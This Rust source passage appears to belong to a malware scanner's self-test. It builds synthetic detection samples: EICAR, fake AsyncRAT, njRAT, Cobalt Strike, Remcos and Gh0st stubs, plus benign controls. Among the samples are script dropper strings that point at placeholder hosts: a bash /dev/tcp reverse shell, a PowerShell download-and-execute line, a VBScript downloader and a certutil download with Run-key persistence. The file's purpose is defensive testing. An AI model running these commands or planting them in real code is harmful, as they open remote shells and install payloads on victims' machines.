pub fn clr_metadata(pe: &crate::scan::pe::PeFile, data: &[u8]) -> Option<Vec<u8>> {
    let off = pe.rva_to_offset(pe.clr_metadata_rva)?;
    let end = off.checked_add(pe.clr_metadata_size as usize)?;
    if end > data.len() {
        return None;
    }
    Some(data[off..end].to_vec())
}

/// Write the full sample set into `dir` and describe each file.
pub fn generate_samples(dir: &Path) -> std::io::Result<Vec<Sample>> {
    std::fs::create_dir_all(dir)?;
    let mut out = Vec::new();
    let mut add = |name: &str,
                   data: Vec<u8>,
                   expect: Expect,
                   family: Option<&'static str>,
                   description: &'static str|
     -> std::io::Result<()> {
        let p = dir.join(name);
        std::fs::write(&p, data)?;
        out.push(Sample { path: p, expect, family, description });
        Ok(())
    };

    add("eicar.com", eicar(), Expect::Malicious, Some("EICAR-Test"), "EICAR test string")?;

    // AsyncRAT-like .NET stub with an encrypted configuration resource.
    let cfg = asyncrat_config_blob(
        "0123456789abcdef",
        "c2.example.test\n8808\ntrue\nAsyncMutex_9f3a\ntrue\nfalse\nGroupName\nhttps://pastebin.com/raw/abc123\nfalse\nfalse\ntrue\nfalse\ntrue\n",
    );
    let meta = MetadataBuilder {
        module_name: "AsyncClient.exe".into(),
        assembly_name: Some("AsyncClient".into()),
        assembly_refs: vec!["System".into(), "System.Windows.Forms".into(), "System.Drawing".into()],
        type_refs: vec![
            ("System.Net.Sockets".into(), "Socket".into()),
            ("System.Security.Cryptography".into(), "Aes".into()),
        ],
        type_defs: vec![
            ("AsyncClient".into(), "Program".into()),
            ("AsyncClient.Algorithm".into(), "Aes256".into()),
            ("AsyncClient.HandlePacket".into(), "Packet".into()),
        ],
        methods: vec!["Main".into(), "Initialize".into(), "Connect".into(), "HandlePacket".into()],
        member_refs: vec!["GetAsyncKeyState".into()],
        manifest_resources: vec![("AsyncClient.Properties.Resources.resources".into(), 0)],
        user_strings: vec!["AsyncMutex_9f3a".into(), "ABORTEXIT".into(), base64_encode(&cfg)],
        blob_items: vec![],
    }
    .build();
    let resources = vec![("AsyncClient.Properties.Resources.resources".to_string(), cfg.clone())];
    let pe = PeBuilder::new()
        .clr(meta, 0x0001_0001, resources)
        .section(".rdata", RW, {
            let mut v = b"AsyncClient".to_vec();
            v.extend_from_slice(b"\0AsyncMutex_9f3a\0ABORTEXIT\0");
            v.extend_from_slice(base64_encode(&cfg).as_bytes());
            v
        })
        .import("KERNEL32.dll", &["VirtualAlloc", "CreateThread"])
        .build();
    add("AsyncRAT_sim.exe", pe, Expect::Malicious, Some("AsyncRAT"), "AsyncRAT-like .NET stub with AES config")?;

    // njRAT-like stub.
    let nj = {
        let mut v = Vec::new();
        v.extend_from_slice(b"im523|'|'|0.7.0|'|'|1177|'|'|192.0.2.10|'|'|campaign|'|'|\0");
        v.extend_from_slice(b"netsh firewall add allowedprogram\0");
        v.extend_from_slice(b"[<==] Keylogger started\0");
        v
    };
    let pe = PeBuilder::new()
        .section(".data", RW, nj)
        .import("KERNEL32.dll", &["GetAsyncKeyState", "CreateProcessA", "VirtualAllocEx"])
        .import("USER32.dll", &["SetWindowsHookExA"])
        .import("WS2_32.dll", &["WSAStartup", "socket", "connect"])
        .build();
    add("njRAT_sim.exe", pe, Expect::Malicious, Some("njRAT"), "njRAT-like stub with pipe-delimited config")?;

    // Cobalt Strike-like beacon with XOR encoded configuration.
    let beacon = cobalt_strike_config("c2.example.test", 443, 5000, 0, 0x69);
    let mut beacon_section = beacon.clone();
    beacon_section.extend_from_slice(b"beacon.dll\0%s as %s\\%s: %d\0");
    let pe = PeBuilder::new()
        .dll(true)
        .section(".data", RW, beacon_section)
        .import("KERNEL32.dll", &["VirtualAlloc", "CreateThread", "GetTickCount"])
        .import("WININET.dll", &["InternetOpenA", "HttpSendRequestA"])
        .build();
    add("beacon_sim.dll", pe, Expect::Malicious, Some("CobaltStrike"), "Cobalt Strike-like beacon config")?;

    // Remcos-like stub with an RC4 encrypted SETTINGS resource.
    let remcos = remcos_config_blob(
        b"Remcos",
        &["2.6.0", "c2.example.test", "2404", "Remcos_Mutex_ABC", "Campaign", "0", "0", "1"],
    );
    let pe = PeBuilder::new()
        .resource(10, "SETTINGS", remcos)
        .section(".rdata", RW, b"Remcos\0Breaking-Security\0remcos_\0".to_vec())
        .import("KERNEL32.dll", &["GetAsyncKeyState", "CreateFileA"])
        .import("USER32.dll", &["SetWindowsHookExA"])
        .build();
    add("Remcos_sim.exe", pe, Expect::Malicious, Some("Remcos"), "Remcos-like stub with RC4 SETTINGS resource")?;

    // Gh0st-like stub.
    let mut gh = gh0st_header("Gh0st", "10.10.10.5", 8000);
    gh.extend_from_slice(b"Gh0stUpdate\0YOURPASSWORD\0");
    let pe = PeBuilder::new()
        .section(".data", RW, gh)
        .import("WS2_32.dll", &["WSAStartup", "connect"])
        .build();
    add("Gh0st_sim.exe", pe, Expect::Malicious, Some("Gh0st"), "Gh0st-like stub with tagged header")?;

    // Script based droppers (strings only, never executed).
    add(
        "stage.ps1",
        b"$u='http://c2.example.test/a.ps1'; IEX (New-Object Net.WebClient).DownloadString($u); Start-Process -WindowStyle Hidden powershell -nop -w hidden -enc SQBFAFgA".to_vec(),
        Expect::Malicious,
        None,
        "PowerShell downloader with encoded command",
    )?;
    add(
        "revshell.sh",
        b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n".to_vec(),
        Expect::Malicious,
        None,
        "bash reverse shell one-liner",
    )?;
    add(
        "dropper.vbs",
        b"Set x = CreateObject(\"MSXML2.ServerXMLHTTP\")\nx.Open \"GET\", \"http://c2.example.test/x.exe\", False\nx.Send\nSet s = CreateObject(\"WScript.Shell\")\ns.Run \"cmd.exe /c payload.exe\", 0\n".to_vec(),
        Expect::Malicious,
        None,
        "VBScript downloader",
    )?;
    add(
        "updater.bat",
        b"@echo off\r\ncertutil -urlcache -split -f http://c2.example.test/u.exe %TEMP%\\u.exe\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d %TEMP%\\u.exe\r\n".to_vec(),
        Expect::Malicious,
        None,
        "batch downloader with Run key persistence",
    )?;

    // Process injection / keylogging API mix (no family, pure heuristics).
    let pe = PeBuilder::new()
        .import(
            "KERNEL32.dll",
            &["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "OpenProcess"],
        )
        .import("USER32.dll", &["SetWindowsHookExA", "GetAsyncKeyState"])
        .section(".rdata", RW, b"Software\\Microsoft\\Windows\\CurrentVersion\\Run\0SeDebugPrivilege\0".to_vec())
        .build();
    add("injector_sim.exe", pe, Expect::Malicious, None, "injection + keylogging API mix")?;

    // A PE masquerading as a Windows system binary.
    let pe = PeBuilder::new().build();
    add("svchost.exe", pe, Expect::Suspicious, None, "PE masquerading as svchost.exe outside System32")?;

    // Benign controls.
    add("clean.txt", b"hello world\nthis file is completely harmless\n".to_vec(), Expect::Clean, None, "plain text")?;
    let pe = PeBuilder::new()
        .section(".rdata", RW, b"The quick brown fox jumps over the lazy dog.\0".to_vec())
        .import("KERNEL32.dll", &["Sleep", "GetTickCount", "ExitProcess", "GetLastError"])
        .import("USER32.dll", &["MessageBoxA"])
        .build();
    add("clean.exe", pe, Expect::Clean, None, "benign PE")?;

    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn pe_builder_produces_parseable_images() {
        for plus in [true, false] {
            let mut b = PeBuilder::new();
            if !plus {
                b = b.pe32();
            }
            let data = b
                .section(".data", RW, b"hello".to_vec())
                .import("KERNEL32.dll", &["Sleep", "ord7"])
                .resource(10, "X", b"abc".to_vec())
                .build();
            let pe = crate::scan::pe::parse(&data).expect("valid PE");
            assert_eq!(pe.is_pe32_plus, plus);
            assert_eq!(pe.import_count, 2);
            assert_eq!(pe.resources.len(), 1);
            // .text .data .idata .rsrc .reloc
            assert_eq!(pe.sections.len(), 5);
            assert!(pe.imports_func("KERNEL32.dll", "ord7"));
        }
    }

    #[test]
    fn large_special_sections_do_not_overlap() {
        // A large import table and a large resource must each get their own
        // space in the file.
        let names: Vec<String> = (0..300).map(|i| format!("Function{}", i)).collect();
        let refs: Vec<&str> = names.iter().map(|s| s.as_str()).collect();
        let big = vec![0x41u8; 20_000];
        let data = PeBuilder::new().import("BIG.dll", &refs).resource(10, "BIG", big).build();
        let pe = crate::scan::pe::parse(&data).unwrap();
        assert_eq!(pe.import_count, 300);
        assert_eq!(pe.resources.len(), 1);
        assert_eq!(pe.resources[0].size, 20_000);
        assert_eq!(pe.resources[0].data.as_ref().unwrap().len(), 20_000);
    }

    #[test]
    fn metadata_builder_roundtrip() {
        let meta = MetadataBuilder {
            module_name: "M.dll".into(),
            assembly_name: Some("Asm".into()),
            assembly_refs: vec!["System".into()],
            type_refs: vec![("N".into(), "T".into())],
            type_defs: vec![("N2".into(), "T2".into())],
            methods: vec!["Main".into()],
            member_refs: vec!["Ref".into()],
            manifest_resources: vec![("R".into(), 0)],
            user_strings: vec!["hello".into()],
            blob_items: vec![vec![1, 2, 3]],
        }
        .build();
        assert_eq!(&meta[..4], b"BSJB");
        assert_eq!(meta.len() % 4, 0);
    }

    #[test]
    fn config_blobs_are_deterministic() {
        let a = asyncrat_config_blob("pw", "hello world");
        let b = asyncrat_config_blob("pw", "hello world");
        assert_eq!(a, b);
        assert!(a.len() >= 48);
        assert_eq!(cobalt_strike_config("h", 1, 2, 3, 0x69)[0], 0x01 ^ 0x69);
        let rc = remcos_config_blob(b"k", &["abc"]);
        assert_eq!(crypto::rc4(b"k", &rc), vec![3, b'a', b'b', b'c']);
        assert_eq!(gh0st_header("Gh0st", "1.2.3.4", 80)[..5], *b"Gh0st");
    }

    #[test]
    fn eicar_is_68_bytes() {
        assert_eq!(eicar().len(), 68);
    }

    #[test]
    fn sample_set_is_written() {
        let dir = std::env::temp_dir().join(format!("wraith-selftest-{}", crate::core::rng::hex_id(6)));
        let samples = generate_samples(&dir).unwrap();
        assert!(samples.len() >= 14);
        for s in &samples {
            assert!(s.path.exists(), "{:?}", s.path);
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
